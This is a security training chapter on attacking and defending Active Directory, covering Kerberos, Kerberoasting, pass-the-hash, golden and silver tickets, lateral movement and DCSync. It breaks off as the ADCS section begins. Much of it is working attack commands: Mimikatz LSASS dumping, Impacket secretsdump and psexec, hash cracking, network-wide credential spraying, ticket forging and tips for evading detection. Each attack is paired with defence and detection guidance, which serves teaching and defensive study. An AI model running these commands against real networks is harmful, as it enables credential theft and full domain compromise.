# Chapter 13: Active Directory Security — Kerberos, BloodHound, and Domain Domination

> **Masterclass Level:** Senior Security Engineer / Red Team Operator  
> **Prerequisites:** Windows networking, basic PKI, basic authentication concepts  
> **Tools Covered:** Mimikatz, Impacket, BloodHound, Certipy, Rubeus, Evil-WinRM, CrackMapExec (cross-platform)

---

## 13.1 Why Active Directory is the Crown Jewel

### Plain English

Imagine an organization of 5,000 employees. Every morning, each of those employees logs into their Windows workstation. They access file servers, email, applications, printers, VPN — everything. Behind all of that authentication, all of those access decisions, sits a single system: Active Directory. One Domain Controller holds the keys to every door in the organization.

This is why attackers who breach corporate networks do not stop at the first machine they compromise. They have one goal: **Domain Admin**. With Domain Admin, they can log into every Windows machine in the organization, read every file, change every password, install any software, and do it all invisibly if they want to. They can create backdoor accounts that survive password resets. They can forge authentication tickets that remain valid for years. They own the organization.

Active Directory has been the target of the most devastating cyber attacks in history. NotPetya (2017) — which caused $10 billion in damages — leveraged AD's credential sharing to spread to every machine in corporate networks. The SolarWinds attack (2020) used AD techniques to maintain persistence across thousands of organizations. The 2021 Colonial Pipeline attack that shut down fuel supplies to the US East Coast began with an AD credential theft.

Here is what makes AD so dangerous from a security perspective:

**1. Everything is connected.** One set of credentials works everywhere. One compromised account can be the foothold for compromising everything.

**2. Backward compatibility is the enemy of security.** AD supports authentication protocols from the 1990s. NTLM — a protocol with fundamental cryptographic weaknesses — is still enabled everywhere because removing it breaks legacy applications. Kerberos RC4 encryption — weak by modern standards — is still the default because it's what all clients support. Every legacy protocol is another attack surface.

**3. Default configurations are dangerous.** Out of the box, any domain user can request a service ticket for any registered service (Kerberoasting). Out of the box, some accounts can be roasted without even authenticating (AS-REP Roasting). Out of the box, the default service account for SQL Server has domain admin rights (misconfiguration that propagates everywhere).

**4. The attacker toolkit is mature and free.** Mimikatz, Impacket, BloodHound, Rubeus, Certipy — these are free, well-documented, actively maintained tools. A junior pentester can run BloodHound and find a path to Domain Admin in minutes. Organizations are defending against decades of accumulated attack research.

**5. The forest is the security boundary, not the domain.** Many organizations have multiple domains in a forest thinking they provide security separation. They do not. A Domain Admin in one domain in a forest can become Domain Admin of every domain in that forest through known techniques. The forest is the true security boundary.

### Technical Depth

```
ACTIVE DIRECTORY CORE ARCHITECTURE:

Forest: corp.com (security boundary — trust is implicit within forest)
├── Schema (defines all object types and attributes)
├── Configuration (sites, services, replication topology)
│
├── Domain: corp.com (root domain)
│   ├── Domain Controller(s) — run AD DS, DNS, Kerberos KDC, LDAP
│   ├── Global Catalog — contains ALL objects from ALL domains (subset of attributes)
│   ├── FSMO Roles (5 roles distributed among DCs):
│   │   ├── Schema Master (forest-wide): controls schema changes
│   │   ├── Domain Naming Master (forest-wide): adds/removes domains
│   │   ├── PDC Emulator (per-domain): password changes, time sync, Group Policy
│   │   ├── RID Master (per-domain): allocates RID pools to DCs
│   │   └── Infrastructure Master (per-domain): phantom object management
│   │
│   ├── Objects:
│   │   ├── Users: CN=John Smith,OU=Finance,DC=corp,DC=com
│   │   ├── Computers: CN=WORKSTATION01,OU=Computers,DC=corp,DC=com
│   │   ├── Groups: security groups, distribution groups
│   │   ├── OUs: Organizational Units (containers for delegation)
│   │   ├── GPOs: Group Policy Objects (applied to OUs)
│   │   └── Service Accounts: regular users with SPNs, or MSA/gMSA
│   │
│   └── Trusts:
│       ├── To child domains: automatic, bidirectional, transitive
│       └── To other domains: manual, configured trust type
│
└── Child Domain: eu.corp.com
    ├── Domain Controller(s)
    └── Trust to parent: automatic, bidirectional, transitive
```

**Key AD Protocols and Ports:**

```
PROTOCOL      PORT         PURPOSE                           SECURITY NOTE
──────────────────────────────────────────────────────────────────────────────
LDAP          389/TCP+UDP  Directory queries                 Plaintext! Use LDAPS
LDAPS         636/TCP      Encrypted LDAP                   Requires cert, use this
Kerberos      88/TCP+UDP   Authentication (preferred)       Default for domain auth
NTLM          N/A          Older auth protocol              Fallback, many weaknesses
SMB           445/TCP      File shares, lateral movement    Pass-the-Hash target
RPC           135/TCP      Remote procedure calls           DCSync, WMI use this
WinRM         5985/5986    PowerShell remoting              Lateral movement
DNS           53/TCP+UDP   Domain name resolution           AD completely depends on DNS
GC (Global)   3268/3269    Global Catalog queries           Forest-wide lookups
```

---

## 13.2 Active Directory Fundamentals — Technical Reference

### Object Classes and Distinguished Names

```
DISTINGUISHED NAME (DN) STRUCTURE:
CN=John Smith,OU=Finance,OU=Users,DC=corp,DC=com

Parsed:
  CN = Common Name (the object's name)
  OU = Organizational Unit (container)
  DC = Domain Component (parts of DNS domain name)

Full DN traversal (right to left):
  DC=com → DC=corp → OU=Users → OU=Finance → CN=John Smith

UPN (User Principal Name): jsmith@corp.com  ← used for login
SAM Account Name: jsmith                     ← used for legacy NTLM, PSExec, etc.
SID: S-1-5-21-2837294744-1938671073-3047040698-1104  ← unique security identifier
```

**Important AD Attributes (that attackers look for):**

```
ATTRIBUTE                    MEANING / ATTACK RELEVANCE
──────────────────────────────────────────────────────────────────────────────
userAccountControl           Bit flags: disabled, password never expires,
                             DONT_REQ_PREAUTH (→ AS-REP roasting), etc.
servicePrincipalName         Registered SPNs → Kerberoasting
memberOf                     Group membership (→ BloodHound edges)
adminCount                   1 = protected by AdminSDHolder (privileged)
pwdLastSet                   When password was last changed
lastLogon / lastLogonDate    Activity tracking
ms-Mcs-AdmPwd               LAPS password (stored in AD for computer objects)
msDS-KeyCredentialLink       Shadow credentials (for ADCS/WebAuthn attacks)
msDS-AllowedToActOnBehalfOf  Resource-based constrained delegation
msDS-SupportedEncryptionTypes  Kerberos encryption types accepted
nTSecurityDescriptor         Object's ACL — who can do what to this object
```

### AD Trusts — Deep Dive

```
TRUST TYPES AND THEIR SECURITY IMPLICATIONS:

TRUST TYPE              DIRECTION    TRANSITIVITY   ATTACK IMPLICATION
────────────────────────────────────────────────────────────────────────────
Parent-child            Bidirectional Transitive    Auto-created, compromise one
                                                    domain → escalate to all

Tree-root               Bidirectional Transitive    Auto-created, same issue

Forest                  Configurable Configurable   Explicit between forests;
                                                    SID filtering enabled by default

External                Configurable Non-transitive Connects to specific domain outside
                                                    forest; SID filtering usually on

Shortcut                Bidirectional Transitive    Performance optimization;
                                                    connects specific domains

TRUST ATTACKS:

1. SID History Attack (if SID filtering disabled):
   - User in domain B has SID history containing SID of Domain Admin in domain A
   - When authenticating to domain A resources, their SID history is used
   - Effectively gives domain A admin rights to a domain B user
   - Requires SID filtering to be disabled on the trust (misconfiguration)

2. Trust Ticket Attack:
   - Compromise domain A, get inter-realm trust key (password of trust account)
   - Forge TGT for domain B with arbitrary group memberships
   - Authenticate to domain B as Domain Admin

3. Foreign Principal Groups:
   - Users from trusted domains can be members of groups in trusting domain
   - If Group A in domain B contains domain A's Domain Admins → they have admin in B
```

---

## 13.3 Kerberos — The Complete Deep Dive

### Plain English

Kerberos is the authentication protocol that Active Directory uses by default. It was designed in the 1980s at MIT and is actually quite elegant. The core idea is: instead of sending your password over the network every time you want to access a resource, you prove to a trusted third party (the KDC — Key Distribution Center, which is your Domain Controller) that you know your password once. The KDC gives you a ticket. You use that ticket to access services. The service trusts the ticket because it was issued by the KDC that both parties trust.

The problem is that the implementation in Windows, and the way real-world AD is configured, creates numerous attack opportunities:
- Tickets are encrypted using NT hashes (MD4 of the password) — fast to crack offline
- Any authenticated user can request a ticket for any registered service — even if they shouldn't use that service
- The master key (`krbtgt`) is rarely rotated — once stolen, it's valid until changed
- Pre-authentication is optional — some accounts can be attacked without even knowing the username's password

### Technical Depth — Kerberos Protocol

```
COMPLETE KERBEROS AUTHENTICATION FLOW:

Step 1: AS-REQ (Authentication Service Request)
        Client → KDC (port 88)
        Contains:
        - Username (plaintext)
        - Pre-authentication data: timestamp encrypted with user's NT hash
          (This proves the client knows the password without sending it)
        - Requested service: krbtgt (to get TGT)

Step 2: AS-REP (Authentication Service Reply)
        KDC → Client
        Contains (if pre-auth succeeds):
        - TGT (Ticket Granting Ticket):
          Encrypted with krbtgt's NT hash
          Contains: username, SID, group SIDs, ticket validity, session key
        - Session key:
          Encrypted with USER's NT hash (client can decrypt this)
          Used to communicate with KDC in step 3

Step 3: TGS-REQ (Ticket Granting Service Request)
        Client → KDC
        Contains:
        - TGT (from step 2)
        - Authenticator: timestamp encrypted with session key (proves ticket ownership)
        - SPN of target service (e.g., MSSQLSvc/dbserver.corp.com:1433)

Step 4: TGS-REP (Ticket Granting Service Reply)
        KDC → Client
        Contains:
        - Service Ticket (ST):
          Encrypted with SERVICE ACCOUNT's NT hash
          Contains: username, SID, group SIDs, ticket validity, service session key
          CLIENT CANNOT READ THIS — it's for the service
        - Service session key:
          Encrypted with session key from step 2
          Used to communicate with the service

Step 5: AP-REQ (Application Request)
        Client → Service
        Contains:
        - Service Ticket (from step 4)
        - Authenticator: encrypted with service session key

Step 6: Service decrypts ticket with ITS OWN NT HASH
        Verifies authenticator timestamp (prevents replay)
        Service now knows WHO the client is (from PAC in ticket)
        Access granted or denied based on PAC contents
```

**Why This Creates Attack Opportunities:**

```
ATTACK OPPORTUNITY 1: KERBEROASTING
  Step 4 in the flow: the service ticket is encrypted with the SERVICE ACCOUNT's NT hash

  Attack: Request service ticket for any SPN as any authenticated user
          Take the encrypted service ticket OFFLINE
          Brute-force / dictionary attack the service account's password
          No lockout! The KDC doesn't know you're cracking offline

  Why it works: RC4 (NTLM hash) is the default encryption for TGS
                RC4 is fast to crack — GPUs do billions of attempts/second
                Service accounts often have static passwords that never change

ATTACK OPPORTUNITY 2: AS-REP ROASTING
  If user has DONT_REQ_PREAUTH flag set:
  Step 1 modified: send AS-REQ WITHOUT pre-authentication data
  Step 2 modified: KDC STILL REPLIES with AS-REP (no authentication required!)
                   The AS-REP contains data encrypted with user's NT hash
                   CRACK IT OFFLINE — same principle as Kerberoasting

  The KDC should require proof you know the password before replying
  If DONT_REQ_PREAUTH is set, it skips this check

ATTACK OPPORTUNITY 3: GOLDEN TICKET (requires krbtgt hash)
  In step 2, TGT is encrypted with krbtgt NT hash
  If we KNOW krbtgt NT hash, we can FORGE our own TGT
  Forged TGT can claim:
    - Any username (Administrator, even nonexistent users)
    - Any group memberships (Enterprise Admins, Domain Admins)
    - Any validity period (up to 10 years)
  Domain Controllers accept forged TGTs because they decrypt correctly

ATTACK OPPORTUNITY 4: SILVER TICKET (requires service account hash)
  In step 5, service validates ticket using ITS OWN hash
  Service does NOT validate with KDC (offline validation)
  If we have service account hash → forge service ticket → service accepts it
  No DC communication → very stealthy
  Only works for that specific service (not a TGT)
```

---

### Kerberoasting — Complete Technical Reference

```bash
# ══════════════════════════════════════════════════════════════
# STEP 1: Find Kerberoastable Accounts
# ══════════════════════════════════════════════════════════════

# PowerShell (from domain-joined machine):
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} `
  -Properties ServicePrincipalName, PasswordLastSet, LastLogonDate, adminCount |
  Select-Object Name, SamAccountName, ServicePrincipalName, PasswordLastSet, LastLogonDate |
  Sort-Object PasswordLastSet

# LDAP query (cross-platform, from Linux):
ldapsearch -x -H ldap://DC_IP -D "user@corp.com" -w 'Password123' \
  -b "DC=corp,DC=com" \
  "(&(objectClass=user)(servicePrincipalName=*))" \
  sAMAccountName servicePrincipalName pwdLastSet

# ══════════════════════════════════════════════════════════════
# STEP 2: Request TGS Tickets (get hashes)
# ══════════════════════════════════════════════════════════════

# Impacket (cross-platform Python — works from Linux/Mac/Windows):
python3 GetUserSPNs.py corp.local/domainuser:Password123 \
  -dc-ip 192.168.1.10 \
  -request \
  -outputfile kerberoast_hashes.txt

# Rubeus (Windows .NET tool):
Rubeus.exe kerberoast /outfile:hashes.txt /rc4opsec

# PowerView (in-memory PowerShell):
Import-Module .\PowerView.ps1
Invoke-Kerberoast -OutputFormat Hashcat | Select-Object Hash | Out-File -Encoding ASCII kerberoast.txt

# Request specific SPN:
python3 GetUserSPNs.py corp.local/user:pass -dc-ip DC_IP \
  -request-user sqlsvc \
  -outputfile sqlsvc_hash.txt

# ══════════════════════════════════════════════════════════════
# STEP 3: Crack the TGS Hash
# ══════════════════════════════════════════════════════════════

# Hash format example (Hashcat mode 13100 = Kerberos 5 TGS-REP etype 23):
# $krb5tgs$23$*sqlsvc$CORP.LOCAL$MSSQLSvc/dbserver.corp.local:1433*$a3f2...

# Hashcat — RC4 (most common, fastest to crack):
hashcat -a 0 -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt \
  --rules-file /usr/share/hashcat/rules/best64.rule

# Hashcat — AES256 (if RC4 disabled — mode 19700):
hashcat -a 0 -m 19700 kerberoast_hashes.txt wordlist.txt

# John the Ripper:
john --wordlist=/usr/share/wordlists/rockyou.txt kerberoast_hashes.txt --format=krb5tgs

# ══════════════════════════════════════════════════════════════
# DEFENSE AGAINST KERBEROASTING
# ══════════════════════════════════════════════════════════════

# 1. Use Managed Service Accounts (MSA) or Group Managed Service Accounts (gMSA):
#    Windows auto-rotates 120-character random password every 30 days → uncrackable
New-ADServiceAccount -Name "SqlServiceGMSA" -DNSHostName "sqlserver.corp.com" \
  -PrincipalsAllowedToRetrieveManagedPassword "SQLServer-Group"

# 2. For existing service accounts: set 25+ character random password:
$SecurePass = ConvertTo-SecureString ([System.Web.Security.Membership]::GeneratePassword(30,5)) -AsPlainText -Force
Set-ADAccountPassword -Identity sqlsvc -NewPassword $SecurePass -Reset

# 3. Detect Kerberoasting — SIEM alerts for:
#    Event ID 4769: A Kerberos service ticket was requested
#    Filter: TicketEncryptionType = 0x17 (RC4) from same account requesting many TGS tickets
#    Single source requesting TGS for 10+ different SPNs in 60 seconds = attack

# 4. AES-only enforcement (makes cracking harder, not impossible):
Set-ADUser sqlsvc -KerberosEncryptionType AES128,AES256
```

---

### AS-REP Roasting — Complete Technical Reference

```bash
# ══════════════════════════════════════════════════════════════
# STEP 1: Find AS-REP Roastable Accounts
# ══════════════════════════════════════════════════════════════

# PowerShell:
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $True} -Properties DoesNotRequirePreAuth |
  Select-Object Name, SamAccountName, PasswordLastSet, LastLogonDate

# LDAP:
ldapsearch -x -H ldap://DC_IP -D "user@corp.com" -w 'Password123' \
  -b "DC=corp,DC=com" \
  "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" \
  sAMAccountName

# ══════════════════════════════════════════════════════════════
# STEP 2: Get AS-REP Hashes
# ══════════════════════════════════════════════════════════════

# Impacket — with valid credentials (better):
python3 GetNPUsers.py corp.local/domainuser:Password123 \
  -dc-ip 192.168.1.10 \
  -request \
  -outputfile asrep_hashes.txt

# Impacket — WITHOUT credentials (only from usernames list):
python3 GetNPUsers.py corp.local/ \
  -usersfile usernames.txt \
  -dc-ip 192.168.1.10 \
  -format hashcat \
  -outputfile asrep_hashes.txt

# Rubeus (Windows):
Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt

# ══════════════════════════════════════════════════════════════
# STEP 3: Crack the Hash
# ══════════════════════════════════════════════════════════════

# Format: $krb5asrep$23$username@DOMAIN:...
# Hashcat mode 18200:
hashcat -a 0 -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt \
  --rules-file /usr/share/hashcat/rules/best64.rule

# ══════════════════════════════════════════════════════════════
# DEFENSE
# ══════════════════════════════════════════════════════════════

# 1. Ensure ALL accounts require pre-authentication:
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $True} |
  Set-ADAccountControl -DoesNotRequirePreAuth $false

# 2. If DONT_REQ_PREAUTH is needed (legacy apps): use strong password +
#    alert on AS-REP requests (Event ID 4768 with pre-auth type 0x0)
```

---

### Pass-the-Hash (PtH) — Technical Reference

```bash
# NTLM AUTHENTICATION — HOW PtH WORKS:
#
# NTLM challenge-response:
# 1. Client → Server: "I want to authenticate as User"
# 2. Server → Client: 8-byte random challenge (nonce)
# 3. Client → Server: Response = NTLM_Hash(NT_Hash, challenge)
#
# KEY INSIGHT: the NT hash IS the credential for NTLM
# You don't need to crack the hash to use it — just use it directly

# ══════════════════════════════════════════════════════════════
# OBTAINING NT HASHES
# ══════════════════════════════════════════════════════════════

# From LSASS memory (requires local admin):
# Mimikatz:
privilege::debug
sekurlsa::logonpasswords    # Dumps all cached credentials including NT hashes
sekurlsa::msv               # Just NTLM hashes

# From SAM database (local accounts, requires SYSTEM):
reg save HKLM\SAM C:\Temp\sam.bak
reg save HKLM\SYSTEM C:\Temp\system.bak
# Transfer and extract:
python3 secretsdump.py -sam sam.bak -system system.bak LOCAL

# Via DCSync (domain accounts, requires DS-Replication rights):
python3 secretsdump.py -just-dc corp.local/admin:password@DC_IP

# ══════════════════════════════════════════════════════════════
# USING NT HASHES (PASS-THE-HASH)
# ══════════════════════════════════════════════════════════════

# Format: domain/user:LMHash:NTHash (use 'aad3b435b51404eeaad3b435b51404ee' for blank LM)

# Impacket PSExec:
python3 psexec.py -hashes aad3b435b51404eeaad3b435b51404ee:NTHashHere \
  corp.local/Administrator@192.168.1.50

# Impacket WMIExec (stealthier, no service created):
python3 wmiexec.py -hashes :NTHash corp.local/Administrator@192.168.1.50

# Impacket SMBExec:
python3 smbexec.py -hashes :NTHash corp.local/Administrator@192.168.1.50

# CrackMapExec (spray PtH across network):
crackmapexec smb 192.168.1.0/24 -u Administrator -H NTHash --local-auth
crackmapexec smb 192.168.1.0/24 -u administrator -H NTHash -d corp.local

# Evil-WinRM:
evil-winrm -i 192.168.1.50 -u Administrator -H NTHash

# ══════════════════════════════════════════════════════════════
# DEFENSE
# ══════════════════════════════════════════════════════════════

# 1. Windows Defender Credential Guard:
#    Protects LSASS in isolated virtualization-based security environment
#    Makes extracting hashes from LSASS much harder
#    Enable via Group Policy: Computer Config → Admin Templates → System → Device Guard

# 2. LAPS (Local Administrator Password Solution):
#    Unique random password per machine → PtH of one machine's admin doesn't work on others

# 3. Disable NTLM where possible:
#    Network Security: Restrict NTLM → enable auditing first, then block
#    Note: some legacy applications break — requires careful testing

# 4. Privileged Access Workstations (PAWs):
#    Admin credentials only used from dedicated hardened workstations
#    Limits where hashes are cached
```

---

### Golden Ticket Attack — Complete Technical Reference

```bash
# PREREQUISITES:
# 1. krbtgt NT hash (from DCSync, etcd, VSS shadow copy of NTDS.dit, etc.)
# 2. Domain SID
# 3. Domain name

# ══════════════════════════════════════════════════════════════
# OBTAINING KRBTGT HASH (DCSync — most common method)
# ══════════════════════════════════════════════════════════════

# Impacket (from Linux/Mac/Windows — cross-platform):
python3 secretsdump.py -just-dc-user krbtgt corp.local/DomainAdmin:Password@DC_IP

# Mimikatz (from domain-joined Windows):
lsadump::dcsync /domain:corp.local /user:krbtgt

# Both return:
# NTLM Hash: aabbccddeeff00112233445566778899 (example)
# History hashes (also useful for persistence)

# ══════════════════════════════════════════════════════════════
# GET DOMAIN SID
# ══════════════════════════════════════════════════════════════

# PowerShell:
(Get-ADDomain).DomainSID.Value
# Returns: S-1-5-21-2837294744-1938671073-3047040698

# Impacket:
python3 lookupsid.py corp.local/user:pass@DC_IP 0

# ══════════════════════════════════════════════════════════════
# FORGE GOLDEN TICKET
# ══════════════════════════════════════════════════════════════

# Impacket ticketer.py (cross-platform, creates .ccache file):
python3 ticketer.py \
  -nthash aabbccddeeff00112233445566778899 \
  -domain-sid S-1-5-21-2837294744-1938671073-3047040698 \
  -domain corp.local \
  -groups 512,513,518,519,520 \
  Administrator

# Use the ticket:
export KRB5CCNAME=Administrator.ccache
python3 psexec.py -k -no-pass corp.local/Administrator@dc.corp.local
python3 secretsdump.py -k -no-pass corp.local/Administrator@dc.corp.local

# Mimikatz (Windows):
kerberos::golden \
  /user:Administrator \
  /domain:corp.local \
  /sid:S-1-5-21-2837294744-1938671073-3047040698 \
  /krbtgt:aabbccddeeff00112233445566778899 \
  /groups:512,513,518,519,520 \
  /ptt  # Inject directly into current session

# Verify injection:
klist

# Access DC directly:
dir \\dc.corp.local\C$

# ══════════════════════════════════════════════════════════════
# GOLDEN TICKET DEFENSE AND DETECTION
# ══════════════════════════════════════════════════════════════

# Prevention:
# 1. Protect Domain Controllers from compromise (they store krbtgt)
# 2. Privileged Access Model: only PAW → DC access
# 3. Tiered administration model

# Detection:
# Honey Account: Create fake "Administrator" account in AD
#   Real admin uses different account
#   Any use of the honey account = Golden Ticket or alert
#
# Event ID 4769: TGS requests with unusual PAC content
# Event ID 4672: Special privileges assigned (high frequency = suspicious)
# SIEM: Alert on tickets with validity period > 10 hours (Golden Tickets often 10 years)
#
# Microsoft ATA / Defender for Identity: specifically detects Golden Tickets

# Remediation when Golden Ticket is detected:
# MUST rotate krbtgt password TWICE
# First rotation: invalidates Golden Tickets using previous password
# BUT: replicated krbtgt still exists for replication windows
# Second rotation (after replication, ~10 hours): invalidates anything using first rotation
# WARNING: rotating too fast breaks active Kerberos sessions for ALL users in domain

# Detection bypass by sophisticated attackers:
# Use 10-hour ticket lifetime (matches normal TGT) instead of 10 years
# Forge as a real user rather than Administrator
# AES encryption instead of RC4 (less detectable by some tools)
```

---

### Silver Ticket Attack — Technical Reference

```bash
# SILVER TICKET: Forge TGS for specific service WITHOUT contacting KDC
# PREREQUISITES: Service account NT hash (NOT krbtgt)
# TARGET: Specific service only (CIFS, HOST, MSSQL, HTTP, etc.)

# WHAT'S IN A SILVER TICKET:
# - Username (any — can claim to be anyone)
# - Group SIDs (any — can claim to be Domain Admin)
# - Target service SPN
# - Validity period
# ENCRYPTED WITH: Service account's NT hash

# ══════════════════════════════════════════════════════════════
# FORGING SILVER TICKETS
# ══════════════════════════════════════════════════════════════

# Impacket ticketer.py:
python3 ticketer.py \
  -nthash ServiceAccountNTHash \
  -domain-sid S-1-5-21-... \
  -domain corp.local \
  -spn MSSQLSvc/dbserver.corp.local:1433 \
  -groups 512,513 \
  FakeAdmin

export KRB5CCNAME=FakeAdmin.ccache
python3 mssqlclient.py -k -no-pass corp.local/FakeAdmin@dbserver.corp.local

# Mimikatz:
kerberos::golden \
  /user:FakeAdmin \
  /domain:corp.local \
  /sid:S-1-5-21-... \
  /rc4:ServiceAccountNTHash \
  /service:cifs \
  /target:fileserver.corp.local \
  /ptt

dir \\fileserver.corp.local\C$  # Works as "FakeAdmin" (Domain Admin group SID in ticket)

# COMMON SILVER TICKET TARGETS:
# CIFS/HOST → file system access, SMB
# HOST → scheduled tasks, WMI
# HTTP → web applications with Windows auth
# MSSQL → database access
# RPCSS → WMI, COM
# WSMAN → WinRM PowerShell remoting

# ══════════════════════════════════════════════════════════════
# WHY SILVER TICKETS ARE STEALTHY
# ══════════════════════════════════════════════════════════════
#
# Normal Kerberos auth:
# Client → KDC (logged at DC) → Service → Access
#
# Silver Ticket:
# Client → Service (forged ticket, NO KDC contact) → Access
#
# DC has NO LOG of this authentication!
# Only the targeted service sees it, and it accepts the ticket silently
# Detection: network monitoring for Kerberos tickets without prior TGT requests,
#            or golden PAC validation (expensive, not widely enabled)

# DEFENSE:
# PAC Validation enabled (kerberos service validates PAC with KDC)
# Service account long random passwords (makes hash theft harder)
# Privileged Access Management for service accounts
```

---

## 13.4 Active Directory Lateral Movement

### Remote Execution Methods — Complete Comparison

```
METHOD          PROTOCOL  PORT    ARTIFACTS                    STEALTHINESS
──────────────────────────────────────────────────────────────────────────────
PsExec          SMB/RPC   445+135 Service created (7045)      LOW
                                  Named pipe (\psexesvc)
                                  Files in ADMIN$
WMI             DCOM/RPC  135+    Process as WmiPrvSE.exe     MEDIUM
                                  Event ID 4688
WinRM           HTTP(S)   5985+   Event ID 4688               MEDIUM
                                  Considered normal admin
SMBExec         SMB       445     Service created              LOW
                                  (different from psexec)
DCOM            DCOM      135+    Event ID 4688               HIGH
                                  Legitimate COM activity
At/Schtasks     SMB/RPC   445+135 Scheduled task artifact     MEDIUM
                                  Event ID 4698

DETECTION FOCUS:
- Event ID 4688: process creation (need command line logging enabled)
- Event ID 7045: new service installed (PsExec artifact)
- Event ID 4648: explicit credential logon (indicates lateral movement)
- Sysmon Event ID 3: network connections (destination + source)
- Sysmon Event ID 1: process creation with parent
```

**Lateral Movement Commands:**

```bash
# ══════════════════════════════════════════════════════════════
# IMPACKET LATERAL MOVEMENT (Linux/Mac/Windows)
# ══════════════════════════════════════════════════════════════

# PSExec — creates service (loud):
python3 psexec.py corp.local/admin:Password123@192.168.1.50
python3 psexec.py -hashes :NTHash corp.local/admin@192.168.1.50

# WMIExec — no service, but leaves WMI artifacts:
python3 wmiexec.py corp.local/admin:Password123@192.168.1.50
python3 wmiexec.py -hashes :NTHash corp.local/admin@192.168.1.50 "whoami"

# SMBExec — like psexec but slightly different artifacts:
python3 smbexec.py corp.local/admin:Password123@192.168.1.50

# ATExec — scheduled task:
python3 atexec.py corp.local/admin:Password123@192.168.1.50 "whoami > C:\out.txt"

# ══════════════════════════════════════════════════════════════
# CrackMapExec — spray across network
# ══════════════════════════════════════════════════════════════

# Password spray:
crackmapexec smb 192.168.1.0/24 -u admin -p Password123 -d corp.local

# PtH spray:
crackmapexec smb 192.168.1.0/24 -u admin -H NTHash

# Execute command on all accessible hosts:
crackmapexec smb 192.168.1.0/24 -u admin -p Password123 -x "whoami"

# Dump SAM from all accessible hosts:
crackmapexec smb 192.168.1.0/24 -u admin -p Password123 --sam

# ══════════════════════════════════════════════════════════════
# EVIL-WINRM — Interactive PowerShell via WinRM
# ══════════════════════════════════════════════════════════════

evil-winrm -i 192.168.1.50 -u admin -p Password123
evil-winrm -i 192.168.1.50 -u admin -H NTHash

# Upload and download files:
# (inside evil-winrm)
upload /local/path/file.exe C:\Windows\Temp\file.exe
download C:\Windows\System32\config\SAM /local/SAM

# ══════════════════════════════════════════════════════════════
# DCOM LATERAL MOVEMENT (Stealthy)
# ══════════════════════════════════════════════════════════════

# PowerShell DCOM lateral movement:
$COM = [Activator]::CreateInstance([Type]::GetTypeFromProgID("MMC20.Application", "192.168.1.50"))
$COM.Document.ActiveView.ExecuteShellCommand("C:\Windows\System32\cmd.exe", $null, "/c calc.exe", "7")

# ShellWindows DCOM:
$com = [Type]::GetTypeFromCLSID('9BA05972-F6A8-11CF-A442-00A0C90A8F39', "192.168.1.50")
$obj = [Activator]::CreateInstance($com)
$obj.Item().Document.Application.ShellExecute("cmd.exe","/c whoami > C:\Temp\out.txt","C:\Windows\System32",$null,0)
```

---

## 13.5 Privilege Escalation to Domain Domination

### DCSync Attack

#### Plain English

DCSync is an attack that mimics a Domain Controller requesting password replication from another DC. Domain Controllers are constantly syncing with each other to ensure they all have the same information. This replication uses a specific protocol, and specific AD permissions are required to use it. If an attacker's account has those permissions — either because they're a Domain Admin or because someone carelessly delegated them — the attacker can pretend to be a DC and ask for everyone's password hash without ever logging into the real DC.

This is one of the most impactful single commands in all of Active Directory attacks. One command. All password hashes in the domain.

#### Technical Depth

```bash
# ══════════════════════════════════════════════════════════════
# PERMISSIONS REQUIRED FOR DCSYNC
# ══════════════════════════════════════════════════════════════

# Required rights on the DOMAIN object:
# - DS-Replication-Get-Changes            (GUID: 1131f6aa-...)
# - DS-Replication-Get-Changes-All        (GUID: 1131f6ad-...)
# Who has these by default:
# - Domain Admins
# - Enterprise Admins
# - Domain Controllers (the actual DCs)
# WHO SHOULD NOT HAVE IT:
# - Regular users, service accounts, help desk (common misconfiguration)

# Find accounts with DCSync rights (PowerView):
Get-ObjectAcl -DistinguishedName "DC=corp,DC=local" -ResolveGUIDs |
  Where-Object {$_.ObjectType -match "DS-Replication-Get-Changes"}

# ══════════════════════════════════════════════════════════════
# RUNNING DCSYNC
# ══════════════════════════════════════════════════════════════

# Impacket secretsdump — all users:
python3 secretsdump.py -just-dc corp.local/DomainAdmin:Password123@DC_IP

# Impacket — specific user:
python3 secretsdump.py -just-dc-user krbtgt corp.local/DomainAdmin:Password@DC_IP
python3 secretsdump.py -just-dc-user Administrator corp.local/DomainAdmin:Password@DC_IP

# Impacket — with NT hash (PtH):
python3 secretsdump.py -just-dc -hashes :NTHash corp.local/DomainAdmin@DC_IP

# Mimikatz (from Windows):
lsadump::dcsync /domain:corp.local /all /csv
lsadump::dcsync /domain:corp.local /user:Administrator
lsadump::dcsync /domain:corp.local /user:krbtgt

# ══════════════════════════════════════════════════════════════
# DCSYNC OUTPUT — WHAT YOU GET
# ══════════════════════════════════════════════════════════════

# Example output (anonymized):
# corp.local\Administrator:500:aad3b435b51404eeaad3b435b51404ee:NTLM_HASH:::
# corp.local\krbtgt:502:NO_PASSWORD:KRBTGT_HASH:::
# corp.local\sqlsvc:1234:aad3b435b51404eeaad3b435b51404ee:SQLSVC_HASH:::
# corp.local\john.smith:1105:aad3b435b51404eeaad3b435b51404ee:JOHN_HASH:::

# Fields: username:RID:LM_hash:NT_hash:::
# Format is compatible with hashcat mode 1000 (NTLM) for cracking

# ══════════════════════════════════════════════════════════════
# DEFENSE AGAINST DCSYNC
# ══════════════════════════════════════════════════════════════

# Detection:
# Event ID 4662: An operation was performed on an object
#   Object Type: {19195a5b-6da0-11d0-afd3-00c04fd930c9} (domainDNS)
#   Access Mask: 0x100 (Replicating Directory Changes)
#   Alert when NON-DC account triggers this

# Microsoft Defender for Identity detects DCSync automatically

# Prevention:
# Regular audit of who has DS-Replication rights
# Tier 0 protection for Domain Admin accounts
# Protected Users security group (limits cached credentials)
```

---

### ADCS Attacks (Active Directory Certificate Services)

#### Plain English

Active Directory Certificate Services (ADCS) is Microsoft's built-in Public Key Infrastructure. Organizations use it to issue certificates for TLS, code signing, smart card login, and more. In 2021, security researchers at SpecterOps (Will Schroeder and Lee Christensen) published a whitepaper called "Certified Pre-Owned" that revealed that ADCS is configured insecurely in the vast majority of organizations — and that those misconfigurations lead to complete domain compromise.

